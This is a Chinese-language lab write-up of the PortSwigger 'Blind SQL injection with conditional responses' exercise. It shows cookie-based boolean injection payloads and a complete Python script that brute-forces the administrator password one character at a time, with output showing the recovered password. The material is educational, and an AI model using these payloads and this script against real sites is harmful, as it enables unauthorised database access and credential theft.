# 2026-12-13 布尔盲注（Blind SQL Injection）

## 一、和前面实验的区别

前面所有实验，**数据直接显示在页面上**：

```
UNION SELECT username,password FROM users
→ 页面直接列出用户名密码
```

盲注不一样：

```
页面什么都不显示
你只能通过「页面反应」判断真假
```

## 二、实验设定

PortSwigger Lab：**Blind SQL injection with conditional responses**

- 网站用 cookie 做访问统计
- `TrackingId` 的值被拼进 SQL 查询
- 结果不显示，但有规律：
  - 条件为真 → 页面出现 `Welcome back!`
  - 条件为假 → 不出现

## 三、第一步：确认注入点

### 正常请求

```
GET / HTTP/1.1
Host: 0a....web-security-academy.net
Cookie: TrackingId=knZDhnrR0TqnOJ22; session=...
```

页面有 `Welcome back!`。

### 恒真条件

```
Cookie: TrackingId=knZDhnrR0TqnOJ22' AND '1'='1; session=...
```

拼接后的 SQL：

```sql
WHERE TrackingId='knZDhnrR0TqnOJ22' AND '1'='1'
```

`'1'='1` 恒真 → 页面有 `Welcome back!`。

### 恒假条件

```
Cookie: TrackingId=knZDhnrR0TqnOJ22' AND '1'='2; session=...
```

`'1'='2` 恒假 → **没有** `Welcome back!`。

**这就是布尔盲注：页面的「有/无」就是数据库回答的「真/假」。**

## 四、第二步：猜密码

### 原理

把「条件」从 `'1'='1` 换成「密码第 N 个字符是不是 X」：

```sql
' AND SUBSTRING((SELECT password FROM users WHERE username='administrator'),1,1)='a'--
```

意思是：

> 「取 administrator 密码的第 1 个字符，是不是 `a`？」

- 是 → 页面有 `Welcome back!`
- 不是 → 没有

### SUBSTRING 语法

```sql
SUBSTRING(字符串, 起始位置, 长度)
```

```
SUBSTRING('hello', 1, 1) → 'h'
SUBSTRING('hello', 2, 1) → 'e'
```

### LENGTH 语法

```sql
LENGTH((SELECT password FROM users WHERE username='administrator'))
```

先知道密码多长，再逐位猜。

## 五、第三步：自动化爆破

手动猜太慢（20 位 × 36 字符 = 720 次请求）。

用 Python 脚本：

```python
import urllib.request
import ssl
import time

BASE = "https://0a52006f0386d51d81b5436d00210020.web-security-academy.net/"
TRACK = "knZDhnrR0TqnOJ22"
SESSION = "4lICmsv1zVMvqQ3uuUN38AXu7qzknTPQ"

ctx = ssl.create_default_context()
ctx.check_hostname = False
ctx.verify_mode = ssl.CERT_NONE


def check(payload):
    cookie = f"TrackingId={TRACK}{payload}; session={SESSION}"
    req = urllib.request.Request(BASE, headers={"Cookie": cookie})
    for attempt in range(3):
        try:
            with urllib.request.urlopen(req, context=ctx, timeout=20) as r:
                body = r.read().decode("utf-8", errors="ignore")
            return "Welcome back!" in body
        except Exception as e:
            if attempt == 2:
                print(f"  [请求出错] {e}")
            time.sleep(1)
    return False


# 1. 验证
print("true:", check("' AND '1'='1"))
print("false:", check("' AND '1'='2"))

# 2. 密码长度
length = 0
for n in range(1, 41):
    if check(f"' AND LENGTH((SELECT password FROM users WHERE username='administrator'))={n}--"):
        length = n
        break
print("length:", length)

# 3. 逐字符
chars = "abcdefghijklmnopqrstuvwxyz0123456789"
pwd = ""
for pos in range(1, length + 1):
    for c in chars:
        payload = f"' AND SUBSTRING((SELECT password FROM users WHERE username='administrator'),{pos},1)='{c}'--"
        if check(payload):
            pwd += c
            print(f"{pos:2d}: {c}  ->  {pwd}")
            break
    time.sleep(0.2)
```

### 输出

```
length: 20
 1: 3  ->  3
 2: c  ->  3c
 3: k  ->  3ck
 ...
20: l  ->  3ckigplhdjkjl6ij9u5l
```

## 六、为什么盲注也能拿数据

| 正常注入 | 盲注 |
|---|---|
| 数据直接显示 | 数据不显示 |
| 看响应内容 | 看响应「有/无」 |
| 一次请求拿一整行 | **一次请求只能回答一个「是/否」** |

盲注的本质：**把数据库变成一个只能回答「是/否」的问答机。**

- 猜长度：20 次请求
- 猜字符：20 × 平均 18 次 = 360 次
- 总共约 380 次请求

**慢，但可靠。**

## 七、踩坑记录

### 坑 1：Cookie 里不能有换行

Cookie 头必须在一行内。手动加 Cookie 时，不要按回车。

### 坑 2：`--` 注释后面不能有 `;`

Cookie 里：

```
TrackingId=xxx' AND ...--
```

`--` 注释掉 SQL 后面的 `'`。如果写成 `--; session=...`，`;` 会被注释掉，但 Cookie 解析器在 `;` 处截断，所以实际发给 SQL 的是 `--`，没问题。

**但更安全的写法是：payload 在 `--` 结束，session 单独一个 Cookie。**

### 坑 3：SSL 握手超时

```
[请求出错] <urlopen error _ssl.c:983: The handshake operation timed out>
```

**原因**：网络抖动，或请求太密集被限流。

**修复**：

1. 加重试（3 次）
2. 加延时（每个字符之间 `time.sleep(0.2)`）
3. 超时设长（20 秒）

## 八、完整流程

```
1. 确认注入点     → ' AND '1'='1 vs '1'='2
2. 猜密码长度     → LENGTH(...) = N
3. 逐字符爆破     → SUBSTRING(...,pos,1)='c'
4. 登录验证       → administrator / 密码
```

## 九、下一步

- 时间盲注（Time-based blind）：页面没变化时，用 `pg_sleep()` 判断真假
- 报错盲注（Error-based blind）：用报错信息带出数据
- 继续 PortSwigger 盲注系列
